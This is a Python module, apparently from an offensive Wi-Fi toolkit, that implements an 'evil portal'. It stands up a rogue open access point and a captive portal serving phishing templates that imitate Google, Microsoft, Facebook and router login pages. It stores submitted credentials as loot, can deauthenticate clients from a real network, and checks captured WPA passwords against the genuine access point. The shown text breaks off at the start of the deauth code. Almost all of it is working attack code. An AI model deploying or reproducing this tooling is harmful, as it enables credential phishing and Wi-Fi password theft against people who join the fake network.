"""Evil-portal captive Wi-Fi tool.

This is a clean-room, Linux/Kali implementation of the workflow made popular
by the **Evil Portal** feature in Bruce firmware
(https://github.com/pr3y/Bruce, AGPL-3.0).  No Bruce source code, HTML or
image assets are copied here; the behaviour was reimplemented from scratch for
CINDER's Python runtime.  See ``assets/portals/README.md``.

What it does
------------
* starts an open ``hostapd`` AP on a spare (or, if necessary, the only)
  AP-capable adapter;
* runs a catch-all ``dnsmasq`` DHCP/DNS service;
* serves an operator-supplied HTML page and the common captive-portal probe
  endpoints;
* captures submitted form fields to a local CSV under
  ``/var/lib/cinder/loot/evilportal``;
* optionally mirrors the AP name from ``<!-- AP="..." -->`` in the first line
  of the template;
* optionally deauths a selected real BSSID from a second monitor adapter;
* optionally verifies a captured WPA password against the real AP from a spare
  managed interface.

Everything is target-specific, confirmed and logged.  The operator token is
required for the small remote admin pages (``/creds``, ``/ssid``, ``/clear``)
so the victim network cannot read the loot.
"""

from __future__ import annotations

import csv
import dataclasses
import datetime as dt
import email.parser
import email.policy
import hmac
import html
import ipaddress
import json
import os
import re
import secrets
import subprocess
import tempfile
import threading
import time
from dataclasses import dataclass
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlparse

from . import apnet, radio, scalpel
from .capability import run as run_cmd
from .capability import tool

BSSID_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")
AP_TAG_RE = re.compile(r'<!--\s*AP\s*=\s*"([^"]*)"\s*-->')
SAFE_STEM_RE = re.compile(r"[^a-z0-9_-]+")

DEFAULT_AP_NAME = "Free Wifi"
DEFAULT_CHANNEL = 6
DEFAULT_GATEWAY = "10.0.0.1"
DEFAULT_DURATION = 120
MIN_DURATION = 15
MAX_DURATION = 3600
MAX_TEMPLATE_BYTES = 2 * 1024 * 1024
MAX_POST_BYTES = 64 * 1024

GATEWAYS = ("10.0.0.1", "172.0.0.1", "192.168.4.1")
PASSWORD_MODES = ("full", "mask", "hidden", "length")
PASSWORD_MODE_LABELS = {
    "full": "full password",
    "mask": "first/last char",
    "hidden": "hidden",
    "length": "length only",
}

_CAPTIVE_EXACT = {
    "/generate_204",
    "/gen_204",
    "/library/test/success.html",
    "/ncsi.txt",
    "/connecttest.txt",
    "/redirect",
    "/success.txt",
    "/canonical.html",
    "/fwlink",
    "/detectportal.firefox.com/success.txt",
    "/client.msftconnecttest.com/redirect",
}
_CAPTIVE_HINTS = (
    "detectportal",
    "connecttest",
    "success",
    "generate",
    "msftconnecttest",
    "clients3.google.com",
    "ncsi",
    "nmcheck",
    "gnome",
    "ubuntu",
    "canonical",
    "networkcheck",
    "hotspot",
)
_IGNORED_FIELDS = {"q", "p1", "p2", "p3", "p4"}
_BUILTIN_ORDER = ("google", "microsoft", "facebook", "instagram", "router_update")


def _template_order(path: Path) -> tuple[int, str]:
    try:
        return (_BUILTIN_ORDER.index(path.stem.lower()), path.name.lower())
    except ValueError:
        return (len(_BUILTIN_ORDER), path.name.lower())


# ---------------------------------------------------------------------------
# Templates
# ---------------------------------------------------------------------------

@dataclass
class PortalTemplate:
    name: str
    path: Path
    builtin: bool = False
    ap_name: str = ""
    size: int = 0
    source: str = "cinder"

    @property
    def csv_stem(self) -> str:
        stem = SAFE_STEM_RE.sub("_", self.path.stem.lower()).strip("_")
        if self.source == "bruce":
            stem = "bruce_" + (stem or "portal")
        return stem or "portal"

    @property
    def detail(self) -> str:
        if self.source == "bruce":
            origin = "Bruce / AGPL"
        else:
            origin = "built-in" if self.builtin else "user"
        tag = self.ap_name or "no AP tag"
        return f"{origin} · {tag}"


def loot_root(paths) -> Path:
    root = Path(paths.data) / "loot" / "evilportal"
    try:
        root.mkdir(parents=True, exist_ok=True, mode=0o700)
        os.chmod(root, 0o700)
    except OSError:
        pass
    return root


def _state_path(paths) -> Path:
    return Path(paths.data) / "evilportal" / "state.json"


def _save_state(paths, state: dict) -> None:
    target = _state_path(paths)
    tmp = None
    try:
        target.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        try:
            os.chmod(target.parent, 0o700)
        except OSError:
            pass
        fd, tmp = tempfile.mkstemp(prefix=".state-", suffix=".tmp",
                                   dir=str(target.parent))
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(json.dumps(state, indent=2) + "\n")
        try:
            os.chmod(tmp, 0o600)
        except OSError:
            pass
        os.replace(tmp, target)
        tmp = None
    except OSError:
        pass
    finally:
        if tmp is not None:
            try:
                os.unlink(tmp)
            except OSError:
                pass


def _clear_state(paths) -> None:
    try:
        _state_path(paths).unlink(missing_ok=True)
    except OSError:
        pass


def runs_root(paths) -> Path:
    return loot_root(paths) / "runs"


def options_path(paths) -> Path:
    return Path(paths.data) / "evilportal.json"


def _template_dirs(paths) -> list[tuple[Path, bool, str]]:
    app = Path(paths.app)
    return [
        (app / "assets" / "portals" / "en", True, "cinder"),
        (app / "assets" / "portals", True, "cinder"),
        (app / "assets" / "portals" / "bruce" / "en", True, "bruce"),
        (app / "assets" / "portals" / "bruce", True, "bruce"),
        (Path(paths.data) / "portals", False, "user"),
        (loot_root(paths) / "templates", False, "user"),
    ]


def _is_relative(path: Path, root: Path) -> bool:
    try:
        return path.is_relative_to(root)
    except AttributeError:  # Python < 3.9
        return str(path).startswith(str(root))


def _safe_first_line(path: Path) -> str:
    try:
        with path.open("r", encoding="utf-8", errors="ignore") as fh:
            return fh.readline(4096)
    except OSError:
        return ""


def parse_ap_tag(text: str) -> str:
    """Return the SSID from a first-line ``<!-- AP="..." -->`` tag."""
    first = (text or "").splitlines()[0] if text else ""
    match = AP_TAG_RE.search(first)
    return clean_ssid(match.group(1), "") if match else ""


def clean_ssid(text: str, fallback: str = DEFAULT_AP_NAME) -> str:
    """Collapse whitespace and clamp an SSID to 32 bytes of UTF-8-safe text."""
    value = " ".join(str(text or "").replace("\x00", "").split())
    # ``#`` starts a comment in hostapd.conf, so keep it out of the SSID.
    value = value.replace("#", "")
    while len(value.encode("utf-8")) > 32:
        value = value[:-1]
    return value or fallback


def _template_from_file(path: Path, builtin: bool,
                        source: str = "cinder") -> PortalTemplate | None:
    try:
        size = path.stat().st_size
    except OSError:
        return None
    if size > MAX_TEMPLATE_BYTES:
        return None
    resolved = path.resolve()
    name = resolved.stem.replace("_", " ").replace("-", " ").strip().title()
    name = name or resolved.name
    if source == "bruce":
        name = "Bruce " + name
    return PortalTemplate(
        name=name,
        path=resolved,
        builtin=builtin,
        ap_name=parse_ap_tag(_safe_first_line(resolved)),
        size=size,
        source=source,
    )


def discover_templates(paths) -> list[PortalTemplate]:
    """List built-in and operator-supplied portal HTML files."""
    found: list[PortalTemplate] = []
    seen: set[Path] = set()
    for directory, builtin, source in _template_dirs(paths):
        if not directory.is_dir():
            continue
        try:
            files = sorted(directory.glob("*.html"), key=_template_order)
            files += sorted(directory.glob("*.htm"), key=_template_order)
        except OSError:
            continue
        for path in files:
            template = _template_from_file(path, builtin, source)
            if template is None or template.path in seen:
                continue
            seen.add(template.path)
            found.append(template)
    return found


def template_from_path(paths, value: str) -> PortalTemplate | None:
    """Resolve an operator-typed path to a template record."""
    raw = Path(str(value or "")).expanduser()
    if not str(raw):
        return None
    candidates: list[Path] = []
    if raw.is_absolute():
        candidates.append(raw)
    else:
        candidates += [raw, Path(paths.data) / raw, Path(paths.data) / "portals" / raw,
                       loot_root(paths) / "templates" / raw, Path(paths.app) / raw]
    builtin_root = (Path(paths.app) / "assets" / "portals").resolve()
    bruce_root = builtin_root / "bruce"
    for candidate in candidates:
        if not candidate.is_file():
            continue
        resolved = candidate.resolve()
        if _is_relative(resolved, bruce_root):
            builtin, source = True, "bruce"
        elif _is_relative(resolved, builtin_root):
            builtin, source = True, "cinder"
        else:
            builtin, source = False, "user"
        return _template_from_file(resolved, builtin, source)
    return None


def read_template(path) -> tuple[str, str, str]:
    """Return ``(html, ap_tag, error)`` for a template path."""
    resolved = Path(path)
    if not resolved.is_file():
        return "", "", f"template not found: {resolved}"
    try:
        if resolved.stat().st_size > MAX_TEMPLATE_BYTES:
            return "", "", f"template is larger than {MAX_TEMPLATE_BYTES} bytes"
        text = resolved.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        return "", "", str(exc)
    return text, parse_ap_tag(text), ""


def default_template(paths) -> PortalTemplate | None:
    templates = discover_templates(paths)
    return templates[0] if templates else None


# ---------------------------------------------------------------------------
# Options
# ---------------------------------------------------------------------------

@dataclass
class PortalOptions:
    template: str = ""
    ap_name: str = ""
    channel: int = DEFAULT_CHANNEL
    gateway: str = DEFAULT_GATEWAY
    duration: int = DEFAULT_DURATION
    iface: str = ""
    deauth: bool = False
    target_ssid: str = ""
    target_bssid: str = ""
    verify: bool = False
    verify_iface: str = ""
    password_mode: str = "full"
    extend_on_activity: bool = True
    extended_duration: int = 300
    nat: bool = False
    upstream: str = ""
    allow_macs: list[str] = dataclasses.field(default_factory=list)
    deny_macs: list[str] = dataclasses.field(default_factory=list)
    max_clients: int = 0
    isolate: bool = False


def _as_int(value, default: int) -> int:
    try:
        return int(value)
    except (TypeError, ValueError):
        return default


def _as_bool(value, default: bool = False) -> bool:
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        return value.strip().lower() in ("1", "true", "yes", "on")
    if value is None:
        return default
    return bool(value)


def load_options(paths) -> PortalOptions:
    try:
        raw = json.loads(options_path(paths).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return PortalOptions()
    if not isinstance(raw, dict):
        return PortalOptions()
    known = {field.name for field in dataclasses.fields(PortalOptions)}
    values = {key: raw[key] for key in raw if key in known}
    options = PortalOptions()
    for field in dataclasses.fields(PortalOptions):
        if field.name in values:
            setattr(options, field.name, values[field.name])
    return normalise_options(paths, options, save=False)


def save_options(paths, options: PortalOptions) -> Path:
    target = options_path(paths)
    target.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    fd, name = tempfile.mkstemp(prefix=".evilportal-", suffix=".tmp",
                                dir=str(target.parent))
    tmp = Path(name)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(json.dumps(dataclasses.asdict(options), indent=2)
                         + "\n")
        try:
            os.chmod(tmp, 0o600)
        except OSError:
            pass
        os.replace(tmp, target)
    except Exception:
        try:
            tmp.unlink(missing_ok=True)
        except OSError:
            pass
        raise
    return target


def normalise_options(paths, options: PortalOptions | None = None,
                      save: bool = True) -> PortalOptions:
    """Clamp values and make sure a usable template is selected."""
    options = options or PortalOptions()
    templates = discover_templates(paths)
    current = template_from_path(paths, options.template) if options.template else None
    if current is None:
        current = templates[0] if templates else None
        if current is not None:
            options.template = str(current.path)
    if not options.ap_name:
        options.ap_name = (current.ap_name if current else "") or DEFAULT_AP_NAME
    options.ap_name = clean_ssid(options.ap_name)
    options.channel = max(1, min(14, _as_int(options.channel, DEFAULT_CHANNEL)))
    options.duration = max(MIN_DURATION, min(MAX_DURATION,
                                             _as_int(options.duration, DEFAULT_DURATION)))
    options.extended_duration = max(MIN_DURATION, min(MAX_DURATION,
                                                      _as_int(options.extended_duration, 300)))
    options.nat = _as_bool(options.nat)
    options.upstream = str(options.upstream or "")
    if isinstance(options.allow_macs, str):
        options.allow_macs = [v.strip() for v in options.allow_macs.split(",") if v.strip()]
    else:
        options.allow_macs = [str(value) for value in (options.allow_macs or [])]
    if isinstance(options.deny_macs, str):
        options.deny_macs = [v.strip() for v in options.deny_macs.split(",") if v.strip()]
    else:
        options.deny_macs = [str(value) for value in (options.deny_macs or [])]
    options.max_clients = max(0, min(128, _as_int(options.max_clients, 0)))
    options.isolate = _as_bool(options.isolate)
    try:
        ipaddress.IPv4Address(str(options.gateway))
        options.gateway = str(options.gateway)
    except ValueError:
        options.gateway = DEFAULT_GATEWAY
    if options.password_mode not in PASSWORD_MODES:
        options.password_mode = "full"
    options.deauth = _as_bool(options.deauth)
    options.verify = _as_bool(options.verify)
    options.extend_on_activity = _as_bool(options.extend_on_activity, True)
    options.target_ssid = str(options.target_ssid or "")
    options.target_bssid = str(options.target_bssid or "")
    options.iface = str(options.iface or "")
    options.verify_iface = str(options.verify_iface or "")
    if save:
        save_options(paths, options)
    return options


def validate_options(paths, options: PortalOptions) -> list[str]:
    errors: list[str] = []
    template = template_from_path(paths, options.template)
    if template is None:
        errors.append("select a portal template")
    if not clean_ssid(options.ap_name, ""):
        errors.append("SSID is empty")
    channel = _as_int(options.channel, 0)
    if not 1 <= channel <= 14:
        errors.append("channel must be 1-14")
    duration = _as_int(options.duration, 0)
    if not MIN_DURATION <= duration <= MAX_DURATION:
        errors.append(f"duration must be {MIN_DURATION}-{MAX_DURATION}s")
    try:
        ip = ipaddress.IPv4Address(str(options.gateway))
        if ip.is_unspecified or ip.is_multicast:
            errors.append("gateway must be a usable IPv4 address")
    except ValueError:
        errors.append("gateway must be an IPv4 address")
    if options.password_mode not in PASSWORD_MODES:
        errors.append("unknown password mode")
    if options.deauth and not BSSID_RE.match(options.target_bssid or ""):
        errors.append("deauth needs a target BSSID")
    return errors


def password_mode_label(mode: str) -> str:
    return PASSWORD_MODE_LABELS.get(mode, mode)


def mask_password(value: str, mode: str) -> str:
    value = str(value or "")
    if mode == "hidden":
        return "*hidden*"
    if mode == "length":
        return f"{len(value)} chars"
    if mode == "mask":
        if len(value) <= 2:
            return "*" * len(value)
        return value[0] + "*" * (len(value) - 2) + value[-1]
    return value


# ---------------------------------------------------------------------------
# Credential store
# ---------------------------------------------------------------------------

CSV_HEADER = ("timestamp", "ssid", "fields", "valid")


def _ignored_key(key: str) -> bool:
    value = str(key or "").strip().lower()
    return (not value or value in _IGNORED_FIELDS
            or value.startswith("cup2") or value.startswith("plain"))


class CredentialStore:
    """Append-only credential CSV with an in-memory view for the UI."""

    def __init__(self, path: Path, ap_name: str, password_mode: str = "full"):
        self.path = Path(path)
        self.ap_name = ap_name
        self.password_mode = password_mode
        self._lock = threading.Lock()
        self._records: list[dict] = []
        self._total = 0
        self.last_cred = ""
        self.last_activity = 0.0

    def capture(self, pairs: list[tuple[str, str]], valid: bool | None = None) -> dict:
        shown: list[tuple[str, str]] = []
        for key, value in pairs:
            if _ignored_key(key):
                continue
            shown.append((str(key), mask_password(value, self.password_mode)
                          if str(key).lower() == "password" else str(value)))
        timestamp = dt.datetime.now().isoformat(timespec="seconds")
        record = {
            "timestamp": timestamp,
            "ssid": self.ap_name,
            "fields": shown,
            "valid": valid,
        }
        if not shown:
            return record
        with self._lock:
            self._records.append(record)
            self._total += 1
            self.last_cred = "\n".join(f"{key[:3]}: {value}" for key, value in shown)
            self.last_activity = time.monotonic()
            self._append(record)
        return record

    def _append(self, record: dict) -> None:
        self.path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        try:
            os.chmod(self.path.parent, 0o700)
        except OSError:
            pass
        fresh = not self.path.exists() or self.path.stat().st_size == 0
        fields_text = ", ".join(f"{key}: {value}" for key, value in record["fields"])
        valid = "" if record["valid"] is None else str(record["valid"]).lower()
        with self.path.open("a", newline="", encoding="utf-8") as fh:
            writer = csv.writer(fh)
            if fresh:
                writer.writerow(CSV_HEADER)
            writer.writerow([record["timestamp"], record["ssid"], fields_text, valid])
        try:
            os.chmod(self.path, 0o600)
        except OSError:
            pass

    def total(self) -> int:
        with self._lock:
            return self._total

    def snapshot(self, limit: int = 100) -> list[dict]:
        with self._lock:
            return list(self._records[-limit:])

    def clear(self) -> None:
        with self._lock:
            self._records.clear()
            self.last_cred = ""
            self._total = 0

    def html_rows(self, limit: int = 100) -> str:
        rows = []
        for record in self.snapshot(limit):
            fields = " · ".join(f"{key}: {value}" for key, value in record["fields"])
            valid = ""
            if record["valid"] is True:
                valid = " <b style='color:#0a7d32'>valid</b>"
            elif record["valid"] is False:
                valid = " <b style='color:#b3261e'>invalid</b>"
            rows.append(
                "<li><small>%s · %s</small><br>%s%s</li>"
                % (html.escape(record["timestamp"]), html.escape(record["ssid"]),
                   html.escape(fields), valid)
            )
        return "\n".join(rows) or "<li><em>No credentials captured yet.</em></li>"


def _mtime(path: Path) -> float:
    try:
        return path.stat().st_mtime
    except OSError:
        return 0.0


def credential_lines(paths, limit: int = 60) -> list[str]:
    """Read the most recent captured rows for the device UI."""
    root = loot_root(paths)
    files = sorted(root.glob("*_creds.csv"), key=_mtime)
    if not files:
        return ["No captured credentials yet.",
                f"Start a portal; loot is written under {root}."]
    out: list[str] = []
    per_file = max(5, limit // max(1, len(files)))
    for path in files:
        out.append(f"# {path.name}")
        try:
            with path.open(newline="", encoding="utf-8", errors="replace") as fh:
                rows = list(csv.reader(fh))
        except OSError as exc:
            out.append(f"!{exc}")
            continue
        if rows and rows[0] and rows[0][0] == "timestamp":
            rows = rows[1:]
        for row in rows[-per_file:]:
            if not row:
                continue
            timestamp = row[0] if len(row) > 0 else ""
            ssid = row[1] if len(row) > 1 else ""
            fields = row[2] if len(row) > 2 else ""
            valid = row[3] if len(row) > 3 else ""
            suffix = f"  [{valid}]" if valid else ""
            out.append(f"{timestamp}  {ssid}  {fields}{suffix}")
        out.append("")
    return out or ["No captured credentials yet."]


def credential_count(paths) -> int:
    total = 0
    for path in loot_root(paths).glob("*_creds.csv"):
        try:
            with path.open(newline="", encoding="utf-8", errors="replace") as fh:
                rows = list(csv.reader(fh))
        except OSError:
            continue
        if rows and rows[0] and rows[0][0] == "timestamp":
            rows = rows[1:]
        total += len(rows)
    return total


# ---------------------------------------------------------------------------
# HTTP portal
# ---------------------------------------------------------------------------

def _journal(path: Path, line: str) -> None:
    try:
        path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        try:
            os.chmod(path.parent, 0o700)
        except OSError:
            pass
        with path.open("a", encoding="utf-8") as fh:
            text = line.replace("\r", " ").replace("\n", " ")[:400]
            fh.write(time.strftime("%Y-%m-%dT%H:%M:%S ") + text + "\n")
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass
    except OSError:
        pass


def _success_page(ap_name: str, message: str = "Connecting…") -> str:
    return (
        "<!doctype html><html><head><meta charset='utf-8'>"
        "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<title>%s</title><style>"
        "body{margin:0;min-height:100vh;display:flex;align-items:center;"
        "justify-content:center;background:#f5f7fb;color:#202124;"
        "font:16px system-ui,-apple-system,Segoe UI,Roboto,sans-serif}"
        ".card{max-width:360px;padding:36px 28px;text-align:center}"
        ".ring{width:54px;height:54px;margin:0 auto 22px;border-radius:50%%;"
        "border:5px solid #dbe4f3;border-top-color:#0b57d0;"
        "animation:spin 1s linear infinite}@keyframes spin{to{transform:rotate(360deg)}}"
        "h1{font-size:20px;font-weight:500;margin:0 0 10px}"
        "p{margin:0;color:#5f6368;font-size:14px;line-height:1.5}"
        "</style></head><body><main class='card'><div class='ring'></div>"
        "<h1>%s</h1><p>%s</p></main></body></html>"
        % (html.escape(ap_name), html.escape(ap_name), html.escape(message))
    )


def _admin_page(title: str, body: str) -> str:
    return (
        "<!doctype html><html><head><meta charset='utf-8'>"
        "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<title>%s</title><style>body{font:15px system-ui,sans-serif;"
        "max-width:720px;margin:30px auto;padding:0 18px;color:#222}"
        "h1{font-size:20px}li{margin:10px 0;padding:10px;background:#f5f7fb;"
        "border-radius:6px;list-style:none}small{color:#666}"
        "input{padding:9px;width:100%%;box-sizing:border-box;margin:8px 0}"
        "button{padding:9px 16px}</style></head><body><h1>%s</h1>%s</body></html>"
        % (html.escape(title), html.escape(title), body)
    )


class PortalHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, address, template_text: str, store: CredentialStore,
                 options: PortalOptions, token: str, journal,
                 job=None):
        super().__init__(address, PortalRequestHandler)
        self.template_text = template_text
        self.store = store
        self.options = options
        self.token = token
        self.journal = journal
        self.job = job
        self.bind_host = str(address[0])
        self.pending_ssid = ""
        self.valid_password: str | None = None
        self.stop_event = threading.Event()
        self.page_views = 0
        self.last_page_view = 0.0

    def note(self, line: str, live: bool = False) -> None:
        self.journal(line)
        if live and self.job is not None:
            self.job.log(line)

    def token_ok(self, provided: str) -> bool:
        return bool(provided) and hmac.compare_digest(
            str(provided).encode("utf-8"), str(self.token).encode("utf-8"))


class PortalRequestHandler(BaseHTTPRequestHandler):
    server_version = "CinderEvilPortal/1.0"
    protocol_version = "HTTP/1.0"

    # -- plumbing -------------------------------------------------------
    def log_message(self, fmt, *args):
        self.server.note("%s %s" % (self.client_address[0], fmt % args))

    def _send(self, status: int, body: str, content_type: str = "text/html; charset=utf-8",
              headers: dict | None = None) -> None:
        data = body.encode("utf-8", "replace")
        try:
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
            self.send_header("Pragma", "no-cache")
            for key, value in (headers or {}).items():
                self.send_header(key, value)
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(data)
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass

    def _redirect(self, location: str) -> None:
        try:
            self.send_response(302)
            self.send_header("Location", location)
            self.send_header("Content-Length", "0")
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass

    def _read_body(self) -> bytes:
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        if length <= 0:
            return b""
        if length > MAX_POST_BYTES:
            self.close_connection = True
            length = MAX_POST_BYTES
        try:
            return self.rfile.read(length)
        except OSError:
            return b""

    @staticmethod
    def _pairs(query: str, body: bytes, content_type: str) -> list[tuple[str, str]]:
        pairs: list[tuple[str, str]] = []
        for key, values in parse_qs(query, keep_blank_values=True).items():
            for value in values:
                pairs.append((key, value))
        if not body:
            return pairs
        lowered = (content_type or "").lower()
        if lowered.startswith("multipart/form-data"):
            try:
                message = email.parser.BytesParser(policy=email.policy.default).parsebytes(
                    b"Content-Type: " + content_type.encode("latin-1") +
                    b"\r\nMIME-Version: 1.0\r\n\r\n" + body
                )
                if message.is_multipart():
                    for part in message.iter_parts():
                        name = part.get_param("name", header="content-disposition")
                        if not name:
                            continue
                        payload = part.get_payload(decode=True) or b""
                        pairs.append((str(name), payload.decode("utf-8", "replace")))
                    return pairs
            except Exception:
                pass
        try:
            raw = body.decode("utf-8", "replace")
        except Exception:
            return pairs
        for key, values in parse_qs(raw, keep_blank_values=True).items():
            for value in values:
                pairs.append((key, value))
        return pairs

    def _host_ok(self) -> bool:
        host = (self.headers.get("Host") or "").split(":", 1)[0].strip().lower()
        if not host:
            return True
        allowed = {self.server.bind_host.lower(), self.server.options.gateway.lower(),
                   "localhost", "127.0.0.1", "::1"}
        return host in allowed

    def _token_from_request(self, query: str) -> str:
        provided = (parse_qs(query, keep_blank_values=True).get("token") or [""])[0]
        if not provided:
            provided = self.headers.get("X-Portal-Token") or ""
        return provided

    # -- handlers -------------------------------------------------------
    def do_GET(self):
        self._handle()

    def do_HEAD(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def _handle(self) -> None:
        parsed = urlparse(self.path)
        path = parsed.path or "/"
        body = self._read_body() if self.command == "POST" else b""
        pairs = self._pairs(parsed.query, body, self.headers.get("Content-Type", ""))
        self.server.note(f"{self.client_address[0]} {self.command} {path}")

        if path == "/creds.csv":
            return self._serve_csv(parsed.query)
        if path == "/creds":
            return self._serve_creds(parsed.query)
        if path == "/clear":
            return self._serve_clear(parsed.query)
        if path == "/ssid":
            return self._serve_ssid(pairs, parsed.query)
        if path in _CAPTIVE_EXACT:
            return self._redirect("http://%s/" % self.server.options.gateway)
        if path == "/hotspot-detect.html":
            return self._send(
                200,
                "<html><head><meta http-equiv='refresh' content='0;url=http://%s/'>"
                "</head><body></body></html>" % self.server.options.gateway,
            )

        # A captured login form can arrive on any path, but ordinary query
        # strings (captive-probe cache busters, assets) are not submissions.
        if pairs and self._looks_like_form(pairs):
            return self._capture(pairs)
        if path in ("/", "/index.html", "/post"):
            return self._serve_portal()
        lowered = path.lower()
        if any(hint in lowered for hint in _CAPTIVE_HINTS):
            return self._redirect("http://%s/" % self.server.options.gateway)
        return self._serve_portal()

    def _looks_like_form(self, pairs: list[tuple[str, str]]) -> bool:
        if self.command == "POST":
            return True
        content_type = (self.headers.get("Content-Type") or "").lower()
        if "form" in content_type:
            return True
        keys = {str(key or "").strip().lower() for key, _value in pairs}
        credential = {"password", "pass", "passwd", "pwd", "email", "user",
                      "username", "login", "account"}
        return bool(keys & credential)

    # -- portal pages ---------------------------------------------------
    def _serve_portal(self) -> None:
        if not self._host_ok():
            return self._redirect("http://%s/" % self.server.options.gateway)
        self.server.page_views += 1
        self.server.last_page_view = time.time()
        self.server.note(f"{self.client_address[0]} page-view #{self.server.page_views}")
        template = self.server.template_text
        if not template:
            template = _success_page(self.server.store.ap_name, "Portal template missing")
        self._send(200, template)

    def _capture(self, pairs: list[tuple[str, str]]) -> None:
        password = next((value for key, value in pairs if key.lower() == "password"), "")
        valid: bool | None = None
        if self.server.options.verify and password:
            valid = verify_credentials(
                self.server.options.target_ssid or self.server.store.ap_name,
                password,
                self.server.options.verify_iface,
                self.server.options.target_bssid,
                timeout=20,
                job=self.server.job,
            )
            if valid:
                self.server.valid_password = password
                self.server.stop_event.set()
        record = self.server.store.capture(pairs, valid=valid)
        if record["fields"]:
            summary = " | ".join(f"{key}: {value}" for key, value in record["fields"])
            summary = summary.replace("\r", " ").replace("\n", " ")[:220]
            self.server.note(f"+ captured from {self.client_address[0]}: {summary}", live=True)
        if valid is True:
            self.server.note("+ password verified against the real AP", live=True)
            self._send(200, _success_page(self.server.store.ap_name,
                                          "Verified. The test portal is stopping."))
        elif valid is False:
            self.server.note("!password failed verification; showing the portal again", live=True)
            self._send(200, self.server.template_text or
                       _success_page(self.server.store.ap_name, "Please try again."))
        else:
            self._send(200, _success_page(self.server.store.ap_name))

    # -- operator endpoints --------------------------------------------
    def _serve_creds(self, query: str) -> None:
        if not self.server.token_ok(self._token_from_request(query)):
            return self._send(404, "Not found")
        body = ("<p><a href='/'>Portal</a> · <a href='/ssid?token=%s'>Change SSID</a>"
                " · <a href='/creds.csv?token=%s'>Download CSV</a>"
                " · <a href='/clear?token=%s'>Clear display</a></p><ul>%s</ul>"
                % (html.escape(self.server.token), html.escape(self.server.token),
                   html.escape(self.server.token), self.server.store.html_rows()))
        self._send(200, _admin_page("Evil Portal credentials", body))

    def _serve_csv(self, query: str) -> None:
        if not self.server.token_ok(self._token_from_request(query)):
            return self._send(404, "Not found")
        try:
            text = self.server.store.path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            text = ",".join(CSV_HEADER) + "\n"
        self._send(200, text, "text/csv; charset=utf-8",
                   {"Content-Disposition": 'attachment; filename="evilportal_creds.csv"'})

    def _serve_clear(self, query: str) -> None:
        if not self.server.token_ok(self._token_from_request(query)):
            return self._send(404, "Not found")
        self.server.store.clear()
        self.server.note(f"{self.client_address[0]} cleared the in-memory credential list", live=True)
        self._send(200, _admin_page(
            "Cleared",
            "<p>The in-memory list was cleared. The CSV on disk is unchanged.</p>"
            "<p><a href='/creds?token=%s'>Back</a></p>" % html.escape(self.server.token),
        ))

    def _serve_ssid(self, pairs: list[tuple[str, str]], query: str) -> None:
        if not self.server.token_ok(self._token_from_request(query)):
            return self._send(404, "Not found")
        value = next((value for key, value in pairs if key.lower() == "ssid"), "")
        if value:
            new_ssid = clean_ssid(value, self.server.store.ap_name)
            self.server.pending_ssid = new_ssid
            self.server.store.ap_name = new_ssid
            return self._send(200, _admin_page(
                "Restarting AP",
                "<p>The portal is restarting with SSID <b>%s</b>. Reconnect to it.</p>"
                % html.escape(new_ssid),
            ))
        body = ("<p>Set a new SSID for the portal.</p>"
                "<form method='post' action='/ssid?token=%s'>"
                "<input name='ssid' value='%s' maxlength='32' required>"
                "<button type='submit'>Apply</button></form>"
                % (html.escape(self.server.token), html.escape(self.server.store.ap_name)))
        self._send(200, _admin_page("Change SSID", body))


# ---------------------------------------------------------------------------
# Optional password verification
# ---------------------------------------------------------------------------

def spare_sta_iface(ap_iface: str = "", data_root=None) -> str:
    """Find a managed, non-default interface for credential verification."""
    try:
        default = radio.default_iface()
        rows = radio.interface_rows()
    except Exception:
        return ""
    candidates = []
    for row in rows:
        name = row.get("name") or ""
        if not name or name == ap_iface or row.get("default") or name == default:
            continue
        if row.get("type") == "managed":
            candidates.append(row)
    candidates.sort(key=lambda row: (not row.get("usb"), row.get("name")))
    return candidates[0]["name"] if candidates else ""


_VERIFY_LOCK = threading.Lock()


def verify_credentials(ssid: str, password: str, iface: str,
                       bssid: str = "", timeout: int = 20, job=None) -> bool:
    """Try the captured password against the real AP on a spare STA iface."""
    if not ssid or not password:
        return False
    if not iface:
        if job is not None:
            job.log("!verify skipped: no spare managed interface")
        return False
    if tool("nmcli") is None:
        if job is not None:
            job.log("!verify skipped: nmcli is missing")
        return False
    argv = ["nmcli", "--wait", str(max(10, min(60, timeout))),
            "dev", "wifi", "connect", ssid, "password", password]
    if bssid and BSSID_RE.match(bssid):
        argv += ["bssid", bssid]
    argv += ["ifname", iface]
    if job is not None:
        job.log(f"# verifying {ssid!r} on {iface} (password hidden)")
    try:
        with _VERIFY_LOCK:
            try:
                rc, out, err = run_cmd(argv, timeout=timeout + 8)
            finally:
                run_cmd(["nmcli", "device", "disconnect", iface], timeout=10)
    except Exception as exc:
        if job is not None:
            job.log(f"!verify failed: {exc}")
        return False
    if rc != 0 and job is not None:
        text = ((out or "") + " " + (err or "")).strip().replace("\n", " ")
        job.log(f"!verify: {text[:120] or f'exit {rc}'}")
    return rc == 0


# ---------------------------------------------------------------------------
# Optional deauth
# ---------------------------------------------------------------------------

def _scapy() -> bool:
    try:
